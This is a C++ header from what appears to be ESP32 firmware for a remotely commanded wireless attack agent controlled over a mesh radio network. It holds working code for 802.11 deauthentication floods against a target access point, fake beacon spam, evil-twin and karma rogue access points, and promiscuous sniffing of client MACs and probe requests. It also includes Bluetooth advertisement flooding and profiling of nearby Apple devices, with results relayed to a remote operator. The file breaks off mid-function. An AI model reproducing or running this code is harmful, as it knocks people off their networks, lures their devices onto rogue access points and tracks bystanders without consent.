#pragma once
// EvilAgent / EvilManaged shared remote-command infrastructure.
// EVIL_AGENT: headless agent with status screen.
// EVIL_MANAGED: NightSignal messenger UI with silent agent listener.
// Both use Evil's core and the NightSignal mesh layer directly (no kernel).
#if defined(EVIL_AGENT) || defined(EVIL_MANAGED)

#include "../../../core/board.h"
#include "../../../core/display.h"
#include "../../../core/input.h"
#include "../../../core/kernel.h"
#include "../../../core/storage.h"
#include "../../../core/theme.h"
#include "../meshtastic/meshnode.h"
#include "../meshtastic/meshradio.h"
#include "../meshtastic/meshservice.h"
#include "remote_proto.h"

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_system.h>
#include <esp_heap_caps.h>
#include <esp_sleep.h>
#ifndef EVIL_BLE_DISABLED
#include <BLEDevice.h>
#include <BLEScan.h>
#include <BLEAdvertisedDevice.h>
#include <BLEClient.h>
#include <BLEUtils.h>
#endif

namespace evil {
namespace agent {

static const char* const LOG_PATH = "/evil/remote/log.txt";
static const char* const LOG_OLD  = "/evil/remote/log_old.txt";
static const uint32_t LOG_MAX = 64 * 1024;

#ifdef EVIL_AGENT
static constexpr Color rgb(uint32_t c) { return (Color)((c >> 8 & 0xf800) | (c >> 5 & 0x07e0) | (c >> 3 & 0x001f)); }
static const Color BG  = rgb(0x0d1117), DIM = rgb(0x8b949e), WHT = rgb(0xffffff);
static const Color GR  = rgb(0x7ee787), RD = rgb(0xff5555), YE = rgb(0xffd479);
static const Color CY  = rgb(0x8be9fd), TITLE = rgb(0x67ea94), OR = rgb(0xffa040);

enum Page { STATUS, HELP, LOG_VIEW };
static Page page = STATUS;
#endif
static bool busy = false;
static volatile bool timedRunning = false;
static volatile bool cancelTimed = false;
static uint32_t lastRefresh = 0, notifyUntil = 0;
static char notifyLine[64] = "";
static char lastCmd[80] = "none yet";
static int logScroll = 0;
static bool powerSave = false;
static uint32_t screenOnUntil = 0;

// scheduled command
static uint32_t schedFireMs = 0;
static rc::Cmd schedCmd = rc::CMD_UNKNOWN;
static char schedParam[64] = "";
static uint32_t schedFrom = 0;

// promiscuous callback state for WiFi monitor/probe/clients
struct PromiscState {
  char buf[2048];
  int off;
  int count;
  uint8_t targetBssid[6];
  bool hasTarget;
};
static PromiscState promState;

static void logToSd(uint32_t from, const char* cmd, const char* result) {
  if (!storage().sdOk()) return;
  storage().mkdirs("/evil/remote");
  fs::File f = storage().open(LOG_PATH, "a", true);
  if (!f) return;
  if (f.size() > LOG_MAX) {
    f.close();
    storage().remove(LOG_OLD);
    storage().rename(LOG_PATH, LOG_OLD);
    f = storage().open(LOG_PATH, "a", true);
    if (!f) return;
  }
  uint32_t u = meshnode::unixNow();
  if (u)
    f.printf("[%02lu:%02lu:%02lu] from=!%08lx cmd=%s result=%s\n",
            (unsigned long)(u / 3600 % 24), (unsigned long)(u / 60 % 60), (unsigned long)(u % 60),
            (unsigned long)from, cmd, result);
  else
    f.printf("[%lums] from=!%08lx cmd=%s result=%s\n",
            (unsigned long)millis(), (unsigned long)from, cmd, result);
  f.close();
}

static void sendResult(uint32_t to, const char* rsp) {
  const char* why = "";
  meshnode::sendText(rsp, to, 0, 0, false, &why);
}

static void sendMultiResult(uint32_t to, const char* cmd, const char* data) {
  rc::ResultParts parts;
  rc::splitResult(cmd, data, &parts);
  for (int i = 0; i < parts.count; i++) {
    sendResult(to, parts.parts[i]);
    if (i < parts.count - 1) { delay(100); meshservice::pump(); }
  }
}

// helper: pump mesh during delays so radio stays alive
static void pumpDelay(uint32_t ms) {
  uint32_t end = millis() + ms;
  while ((int32_t)(end - millis()) > 0) {
    meshservice::pump();
    delay(10);
  }
}

// ---- WiFi Recon ----
static void execWifiScan(uint32_t from) {
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_SCAN", "STARTED"); sendResult(from, rsp); }
  WiFi.mode(WIFI_STA);
  int found = WiFi.scanNetworks(false, true, false, 300);
  char buf[1024] = "";
  int off = 0;
  for (int i = 0; i < found && off < (int)sizeof(buf) - 60; i++) {
    off += snprintf(buf + off, sizeof(buf) - (size_t)off, "%s,%d,ch%d,%s;",
                    WiFi.SSID(i).c_str(), WiFi.RSSI(i), WiFi.channel(i),
                    WiFi.encryptionType(i) == WIFI_AUTH_OPEN ? "open" : "sec");
  }
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", found);
  char data[1200]; snprintf(data, sizeof(data), "%s%s", header, buf);
  sendMultiResult(from, "WIFI_SCAN", data);
  WiFi.scanDelete();
  WiFi.mode(WIFI_OFF);
}

static void execWifiStatus(uint32_t from) {
  const char* st = "idle";
  if (WiFi.status() == WL_CONNECTED) st = "connected";
  else if (WiFi.getMode() != WIFI_OFF) st = "on";
  char data[128]; snprintf(data, sizeof(data), "%s|IP=%s|RSSI=%d",
                           st, WiFi.localIP().toString().c_str(), WiFi.RSSI());
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_STATUS", data);
  sendResult(from, rsp);
}

static void promiscCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (promState.off >= (int)sizeof(promState.buf) - 40) return;
  const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
  if (pkt->rx_ctrl.sig_len < 24) return;
  const uint8_t* f = pkt->payload;
  uint8_t subtype = (f[0] >> 4) & 0x0F;
  uint8_t ftype = (f[0] >> 2) & 0x03;
  char mac[18];
  snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X", f[10], f[11], f[12], f[13], f[14], f[15]);
  // dedup: skip if already in buf
  if (strstr(promState.buf, mac)) return;
  const char* typeStr = ftype == 0 ? "mgmt" : ftype == 2 ? "data" : "ctrl";
  promState.off += snprintf(promState.buf + promState.off, sizeof(promState.buf) - (size_t)promState.off,
                            "%s,%s,%d;", mac, typeStr, pkt->rx_ctrl.rssi);
  promState.count++;
}

static void execWifiClients(uint32_t from, const char* bssidStr) {
  uint8_t bssid[6];
  if (sscanf(bssidStr, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
             &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]) != 6) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_CLIENTS", "FAIL|bad BSSID");
    sendResult(from, rsp); return;
  }
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_CLIENTS", "STARTED"); sendResult(from, rsp); }
  memset(&promState, 0, sizeof(promState));
  memcpy(promState.targetBssid, bssid, 6);
  promState.hasTarget = true;
  WiFi.mode(WIFI_STA);
  esp_wifi_start();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb([](void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_DATA) return;
    const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
    if (pkt->rx_ctrl.sig_len < 24) return;
    const uint8_t* f = pkt->payload;
    // check BSSID matches (addr3 for data frames from AP)
    bool match = memcmp(f + 4, promState.targetBssid, 6) == 0 ||
                 memcmp(f + 10, promState.targetBssid, 6) == 0 ||
                 memcmp(f + 16, promState.targetBssid, 6) == 0;
    if (!match) return;
    // SA = addr2
    char mac[18];
    snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X", f[10], f[11], f[12], f[13], f[14], f[15]);
    // skip if it's the BSSID itself
    if (memcmp(f + 10, promState.targetBssid, 6) == 0) return;
    if (promState.off >= (int)sizeof(promState.buf) - 30) return;
    if (strstr(promState.buf, mac)) return;
    promState.off += snprintf(promState.buf + promState.off, sizeof(promState.buf) - (size_t)promState.off,
                              "%s,%d;", mac, pkt->rx_ctrl.rssi);
    promState.count++;
  });
  timedRunning = true;
  for (int i = 0; i < 100 && !cancelTimed; i++) { pumpDelay(100); }
  timedRunning = false;
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", promState.count);
  char data[2200]; snprintf(data, sizeof(data), "%s%s", header, promState.buf);
  sendMultiResult(from, "WIFI_CLIENTS", data);
}

static void execWifiMonitor(uint32_t from, const char* chanStr) {
  int ch = atoi(chanStr);
  if (ch < 1 || ch > 14) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_MONITOR", "FAIL|bad channel");
    sendResult(from, rsp); return;
  }
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_MONITOR", "STARTED"); sendResult(from, rsp); }
  memset(&promState, 0, sizeof(promState));
  WiFi.mode(WIFI_STA);
  esp_wifi_start();
  esp_wifi_set_channel((uint8_t)ch, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous_rx_cb(promiscCb);
  esp_wifi_set_promiscuous(true);
  timedRunning = true;
  for (int i = 0; i < 100 && !cancelTimed; i++) { pumpDelay(100); }
  timedRunning = false;
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", promState.count);
  char data[2200]; snprintf(data, sizeof(data), "%s%s", header, promState.buf);
  sendMultiResult(from, "WIFI_MONITOR", data);
}

static void execWifiProbe(uint32_t from) {
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_PROBE", "STARTED"); sendResult(from, rsp); }
  memset(&promState, 0, sizeof(promState));
  WiFi.mode(WIFI_STA);
  esp_wifi_start();
  esp_wifi_set_promiscuous_rx_cb([](void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_MGMT) return;
    const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
    if (pkt->rx_ctrl.sig_len < 24) return;
    const uint8_t* f = pkt->payload;
    if ((f[0] & 0xFC) != 0x40) return;  // probe request subtype = 0100
    char mac[18];
    snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X", f[10], f[11], f[12], f[13], f[14], f[15]);
    // extract SSID from tagged params
    char ssid[33] = "";
    if (pkt->rx_ctrl.sig_len > 25) {
      uint8_t ssidLen = f[25];
      if (ssidLen > 0 && ssidLen < 33 && 26 + ssidLen <= (int)pkt->rx_ctrl.sig_len)
        memcpy(ssid, f + 26, ssidLen);
    }
    if (promState.off >= (int)sizeof(promState.buf) - 60) return;
    promState.off += snprintf(promState.buf + promState.off, sizeof(promState.buf) - (size_t)promState.off,
                              "%s,\"%s\",%d;", mac, ssid[0] ? ssid : "*", pkt->rx_ctrl.rssi);
    promState.count++;
  });
  esp_wifi_set_promiscuous(true);
  timedRunning = true;
  for (int i = 0; i < 100 && !cancelTimed; i++) { pumpDelay(100); }
  timedRunning = false;
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", promState.count);
  char data[2200]; snprintf(data, sizeof(data), "%s%s", header, promState.buf);
  sendMultiResult(from, "WIFI_PROBE", data);
}

static void execWifiSignal(uint32_t from, const char* bssidStr) {
  uint8_t bssid[6];
  if (sscanf(bssidStr, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
             &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]) != 6) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_SIGNAL", "FAIL|bad BSSID");
    sendResult(from, rsp); return;
  }
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_SIGNAL", "STARTED"); sendResult(from, rsp); }
  WiFi.mode(WIFI_STA);
  int rssiVals[5], n = 0;
  timedRunning = true;
  for (int i = 0; i < 5 && !cancelTimed; i++) {
    int found = WiFi.scanNetworks(false, true, false, 200);
    for (int j = 0; j < found; j++) {
      if (memcmp(WiFi.BSSID(j), bssid, 6) == 0) {
        rssiVals[n++] = WiFi.RSSI(j);
        break;
      }
    }
    WiFi.scanDelete();
    if (i < 4 && !cancelTimed) pumpDelay(800);
  }
  timedRunning = false;
  WiFi.mode(WIFI_OFF);
  if (n == 0) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_SIGNAL", "FAIL|AP not found");
    sendResult(from, rsp); return;
  }
  int mn = rssiVals[0], mx = rssiVals[0], sum = 0;
  for (int i = 0; i < n; i++) { sum += rssiVals[i]; if (rssiVals[i] < mn) mn = rssiVals[i]; if (rssiVals[i] > mx) mx = rssiVals[i]; }
  char data[64]; snprintf(data, sizeof(data), "DONE|readings=%d|min=%d|max=%d|avg=%d", n, mn, mx, sum / n);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_SIGNAL", data);
  sendResult(from, rsp);
}

static void execWifiConnect(uint32_t from, const char* param) {
  // param: ssid|password
  char ssid[33] = "", pass[65] = "";
  const char* pipe = strchr(param, '|');
  if (pipe) {
    int n = (int)(pipe - param); if (n > 32) n = 32;
    memcpy(ssid, param, (size_t)n); ssid[n] = 0;
    snprintf(pass, sizeof(pass), "%s", pipe + 1);
  } else {
    snprintf(ssid, sizeof(ssid), "%s", param);
  }
  WiFi.mode(WIFI_STA);
  WiFi.begin(ssid, pass[0] ? pass : nullptr);
  uint32_t start = millis();
  while (WiFi.status() != WL_CONNECTED && millis() - start < 10000) { pumpDelay(200); }
  if (WiFi.status() == WL_CONNECTED) {
    char data[80]; snprintf(data, sizeof(data), "OK|IP=%s", WiFi.localIP().toString().c_str());
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_CONNECT", data);
    sendResult(from, rsp);
  } else {
    WiFi.disconnect(true); WiFi.mode(WIFI_OFF);
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_CONNECT", "FAIL|timeout");
    sendResult(from, rsp);
  }
}

static void execWifiDisconnect(uint32_t from) {
  WiFi.disconnect(true); WiFi.mode(WIFI_OFF);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_DISCONNECT", "OK");
  sendResult(from, rsp);
}

// ---- WiFi Active ----
static void execWifiFlood(uint32_t from, const char* bssidStr) {
  uint8_t bssid[6];
  if (sscanf(bssidStr, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
             &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]) != 6) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_FLOOD", "FAIL|bad BSSID");
    sendResult(from, rsp); return;
  }
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_FLOOD", "STARTED"); sendResult(from, rsp); }
  WiFi.mode(WIFI_STA);
  esp_wifi_start();
  esp_wifi_set_promiscuous(true);
  uint8_t pkt[26] = {0xC0, 0x00, 0x3A, 0x01};
  memcpy(pkt + 4, bssid, 6);
  memcpy(pkt + 10, bssid, 6);
  memcpy(pkt + 16, bssid, 6);
  pkt[24] = 0x07; pkt[25] = 0x00;
  int sent = 0;
  timedRunning = true;
  uint32_t end = millis() + 5000;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    if (esp_wifi_80211_tx(WIFI_IF_STA, pkt, sizeof(pkt), false) == ESP_OK) sent++;
    delay(2);
    if (sent % 50 == 0) meshservice::pump();
  }
  timedRunning = false;
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
  char data[64]; snprintf(data, sizeof(data), "DONE|sent=%d", sent);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_FLOOD", data);
  sendResult(from, rsp);
}

static void execWifiFloodAll(uint32_t from, const char* bssidStr) {
  uint8_t bssid[6];
  if (sscanf(bssidStr, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
             &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]) != 6) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_FLOOD_ALL", "FAIL|bad BSSID");
    sendResult(from, rsp); return;
  }
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_FLOOD_ALL", "STARTED"); sendResult(from, rsp); }
  WiFi.mode(WIFI_STA);
  esp_wifi_start();
  esp_wifi_set_promiscuous(true);
  uint8_t pkt[26] = {0xC0, 0x00, 0x3A, 0x01};
  uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  memcpy(pkt + 4, bcast, 6);   // DA = broadcast
  memcpy(pkt + 10, bssid, 6);  // SA = BSSID
  memcpy(pkt + 16, bssid, 6);  // BSSID
  pkt[24] = 0x07; pkt[25] = 0x00;
  int sent = 0;
  timedRunning = true;
  uint32_t end = millis() + 5000;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    if (esp_wifi_80211_tx(WIFI_IF_STA, pkt, sizeof(pkt), false) == ESP_OK) sent++;
    delay(2);
    if (sent % 50 == 0) meshservice::pump();
  }
  timedRunning = false;
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
  char data[64]; snprintf(data, sizeof(data), "DONE|sent=%d", sent);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_FLOOD_ALL", data);
  sendResult(from, rsp);
}

static void execWifiBeacon(uint32_t from, const char* ssidList) {
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_BEACON", "STARTED"); sendResult(from, rsp); }
  char ssids[20][33]; int nSsids = 0;
  char tmp[200]; snprintf(tmp, sizeof(tmp), "%s", ssidList);
  char* tok = strtok(tmp, ",");
  while (tok && nSsids < 20) { snprintf(ssids[nSsids], 33, "%s", tok); nSsids++; tok = strtok(nullptr, ","); }
  if (nSsids == 0) { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_BEACON", "FAIL|no SSIDs"); sendResult(from, rsp); return; }
  WiFi.mode(WIFI_STA);
  esp_wifi_start();
  esp_wifi_set_promiscuous(true);
  int sent = 0;
  timedRunning = true;
  uint32_t end = millis() + 10000;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    for (int s = 0; s < nSsids && !cancelTimed; s++) {
      int ssidLen = (int)strlen(ssids[s]);
      uint8_t pkt[128]; memset(pkt, 0, sizeof(pkt));
      pkt[0] = 0x80; // beacon
      memset(pkt + 4, 0xFF, 6); // DA = broadcast
      uint8_t fakeMac[6] = {0xDE, 0xAD, (uint8_t)s, (uint8_t)(sent & 0xFF), 0xBE, 0xEF};
      memcpy(pkt + 10, fakeMac, 6); // SA
      memcpy(pkt + 16, fakeMac, 6); // BSSID
      // fixed params (timestamp, interval, capabilities)
      pkt[24] = 0x00; pkt[32] = 0x64; pkt[33] = 0x00; pkt[34] = 0x11; pkt[35] = 0x04;
      // SSID tagged parameter
      pkt[36] = 0x00; pkt[37] = (uint8_t)ssidLen;
      memcpy(pkt + 38, ssids[s], (size_t)ssidLen);
      int pktLen = 38 + ssidLen;
      // supported rates
      pkt[pktLen] = 0x01; pkt[pktLen+1] = 0x08;
      pkt[pktLen+2] = 0x82; pkt[pktLen+3] = 0x84; pkt[pktLen+4] = 0x8b; pkt[pktLen+5] = 0x96;
      pkt[pktLen+6] = 0x24; pkt[pktLen+7] = 0x30; pkt[pktLen+8] = 0x48; pkt[pktLen+9] = 0x6c;
      pktLen += 10;
      if (esp_wifi_80211_tx(WIFI_IF_STA, pkt, pktLen, false) == ESP_OK) sent++;
      delay(1);
    }
    meshservice::pump();
  }
  timedRunning = false;
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
  char data[64]; snprintf(data, sizeof(data), "DONE|sent=%d|ssids=%d", sent, nSsids);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_BEACON", data);
  sendResult(from, rsp);
}

static void execWifiClone(uint32_t from, const char* ssid) {
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_CLONE", "STARTED"); sendResult(from, rsp); }
  WiFi.mode(WIFI_AP);
  WiFi.softAP(ssid, nullptr, 6, 0, 4);
  int clients = 0;
  timedRunning = true;
  uint32_t end = millis() + 30000;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    int n = WiFi.softAPgetStationNum();
    if (n > clients) clients = n;
    pumpDelay(500);
  }
  timedRunning = false;
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
  char data[64]; snprintf(data, sizeof(data), "DONE|max_clients=%d", clients);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_CLONE", data);
  sendResult(from, rsp);
}

static void execWifiRespond(uint32_t from) {
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_RESPOND", "STARTED"); sendResult(from, rsp); }
  memset(&promState, 0, sizeof(promState));
  WiFi.mode(WIFI_STA);
  esp_wifi_start();
  // collect probes for 5s
  esp_wifi_set_promiscuous_rx_cb([](void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_MGMT) return;
    const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
    if (pkt->rx_ctrl.sig_len < 26) return;
    const uint8_t* f = pkt->payload;
    if ((f[0] & 0xFC) != 0x40) return;
    uint8_t ssidLen = f[25];
    if (ssidLen == 0 || ssidLen > 32 || 26 + ssidLen > (int)pkt->rx_ctrl.sig_len) return;
    char ssid[33] = "";
    memcpy(ssid, f + 26, ssidLen);
    char mac[18];
    snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X", f[10], f[11], f[12], f[13], f[14], f[15]);
    if (promState.off >= (int)sizeof(promState.buf) - 60) return;
    promState.off += snprintf(promState.buf + promState.off, sizeof(promState.buf) - (size_t)promState.off,
                              "%s,\"%s\";", mac, ssid);
    promState.count++;
  });
  esp_wifi_set_promiscuous(true);
  timedRunning = true;
  for (int i = 0; i < 50 && !cancelTimed; i++) pumpDelay(100);
  esp_wifi_set_promiscuous(false);
  // extract first SSID seen
  char bestSsid[33] = "FreeWiFi";
  if (promState.buf[0]) {
    const char* q1 = strchr(promState.buf, '"');
    if (q1) { const char* q2 = strchr(q1 + 1, '"'); if (q2 && q2 - q1 - 1 < 33) { memcpy(bestSsid, q1+1, (size_t)(q2-q1-1)); bestSsid[q2-q1-1] = 0; } }
  }
  // start AP with that SSID for 25s
  WiFi.mode(WIFI_AP);
  WiFi.softAP(bestSsid, nullptr, 6, 0, 4);
  int clients = 0;
  uint32_t end = millis() + 25000;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    int n = WiFi.softAPgetStationNum();
    if (n > clients) clients = n;
    pumpDelay(500);
  }
  timedRunning = false;
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
  char data[256]; snprintf(data, sizeof(data), "DONE|ap=\"%s\"|probes=%d|clients=%d|%s",
                           bestSsid, promState.count, clients, promState.buf);
  sendMultiResult(from, "WIFI_RESPOND", data);
}

static void execWifiPortal(uint32_t from, const char* ssid) {
  // Simplified captive portal: open AP, no actual page served (would need full HTTP server)
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_PORTAL", "STARTED"); sendResult(from, rsp); }
  WiFi.mode(WIFI_AP);
  WiFi.softAP(ssid, nullptr, 6, 0, 4);
  int clients = 0;
  timedRunning = true;
  uint32_t end = millis() + 60000;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    int n = WiFi.softAPgetStationNum();
    if (n > clients) clients = n;
    pumpDelay(500);
  }
  timedRunning = false;
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
  char data[64]; snprintf(data, sizeof(data), "DONE|max_clients=%d|no_creds(simplified)", clients);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_PORTAL", data);
  sendResult(from, rsp);
}

// ---- Bluetooth ----
static void execBleScan(uint32_t from) {
#ifndef EVIL_BLE_DISABLED
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_SCAN", "STARTED"); sendResult(from, rsp); }
  BLEDevice::init("");
  BLEScan* scan = BLEDevice::getScan();
  scan->setActiveScan(true);
  BLEScanResults* results = scan->start(5, false);
  char buf[1024] = "";
  int off = 0, cnt = results ? results->getCount() : 0;
  for (int i = 0; i < cnt && off < (int)sizeof(buf) - 80; i++) {
    BLEAdvertisedDevice d = results->getDevice(i);
    off += snprintf(buf + off, sizeof(buf) - (size_t)off, "%s,%s,%d;",
                    d.getName().c_str(), d.getAddress().toString().c_str(), d.getRSSI());
  }
  BLEDevice::deinit(true);
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", cnt);
  char data[1200]; snprintf(data, sizeof(data), "%s%s", header, buf);
  sendMultiResult(from, "BLE_SCAN", data);
#else
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_SCAN", "FAIL|BLE disabled");
  sendResult(from, rsp);
#endif
}

static void execBleStatus(uint32_t from) {
#ifndef EVIL_BLE_DISABLED
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_STATUS", "available");
#else
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_STATUS", "disabled");
#endif
  sendResult(from, rsp);
}

static void execBleFlood(uint32_t from, const char* name) {
#ifndef EVIL_BLE_DISABLED
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_FLOOD", "STARTED"); sendResult(from, rsp); }
  BLEDevice::init(name);
  BLEAdvertising* adv = BLEDevice::getAdvertising();
  adv->setMinInterval(0x20);
  adv->setMaxInterval(0x40);
  adv->start();
  int sent = 0;
  timedRunning = true;
  uint32_t end = millis() + 10000;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    sent++;
    pumpDelay(50);
  }
  timedRunning = false;
  adv->stop();
  BLEDevice::deinit(true);
  char data[64]; snprintf(data, sizeof(data), "DONE|~%d adv cycles", sent);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_FLOOD", data);
  sendResult(from, rsp);
#else
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_FLOOD", "FAIL|BLE disabled");
  sendResult(from, rsp);
#endif
}

static void execBleApple(uint32_t from) {
#ifndef EVIL_BLE_DISABLED
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_APPLE", "STARTED"); sendResult(from, rsp); }
  BLEDevice::init("");
  BLEScan* scan = BLEDevice::getScan();
  scan->setActiveScan(true);
  char buf[1024] = ""; int off = 0, cnt = 0;
  timedRunning = true;
  BLEScanResults* results = scan->start(10, false);
  timedRunning = false;
  int total = results ? results->getCount() : 0;
  for (int i = 0; i < total && off < (int)sizeof(buf) - 80; i++) {
    BLEAdvertisedDevice d = results->getDevice(i);
    String mfgS = d.getManufacturerData(); std::string mfg(mfgS.c_str(), mfgS.length());
    if (mfg.size() >= 2 && (uint8_t)mfg[0] == 0x4C && (uint8_t)mfg[1] == 0x00) {
      const char* svc = "Apple";
      if (mfg.size() >= 3) {
        uint8_t t = (uint8_t)mfg[2];
        if (t == 0x05) svc = "AirDrop";
        else if (t == 0x07) svc = "AirPods";
        else if (t == 0x0C) svc = "Handoff";
        else if (t == 0x10) svc = "NearbyAction";
        else if (t == 0x12) svc = "FindMy";
      }
      off += snprintf(buf + off, sizeof(buf) - (size_t)off, "%s,%s,%s,%d;",
                      d.getAddress().toString().c_str(), d.getName().c_str(), svc, d.getRSSI());
      cnt++;
    }
  }
  BLEDevice::deinit(true);
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", cnt);
  char data[1200]; snprintf(data, sizeof(data), "%s%s", header, buf);
  sendMultiResult(from, "BLE_APPLE", data);
#else
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_APPLE", "FAIL|BLE disabled");
  sendResult(from, rsp);
#endif
}

static void execBleFindMy(uint32_t from, const char* param) {
  // Simplified: just report state, actual FindMy beacon needs crypto keys
  bool on = (strcmp(param, "on") == 0 || strcmp(param, "ON") == 0);
  char data[48]; snprintf(data, sizeof(data), "%s|note=simplified,no crypto keys", on ? "ON" : "OFF");
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_FINDMY", data);
  sendResult(from, rsp);
}

static void execBleFlipper(uint32_t from) {
#ifndef EVIL_BLE_DISABLED
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_FLIPPER", "STARTED"); sendResult(from, rsp); }
  BLEDevice::init("");
  BLEScan* scan = BLEDevice::getScan();
  scan->setActiveScan(true);
  char buf[512] = ""; int off = 0, cnt = 0;
  timedRunning = true;
  BLEScanResults* results = scan->start(10, false);
  timedRunning = false;
  int total = results ? results->getCount() : 0;
  for (int i = 0; i < total && off < (int)sizeof(buf) - 60; i++) {
    BLEAdvertisedDevice d = results->getDevice(i);
    String nameS = d.getName(); std::string name(nameS.c_str(), nameS.length());
    // Flipper Zero default BLE name pattern
    if (name.find("Flipper") != std::string::npos) {
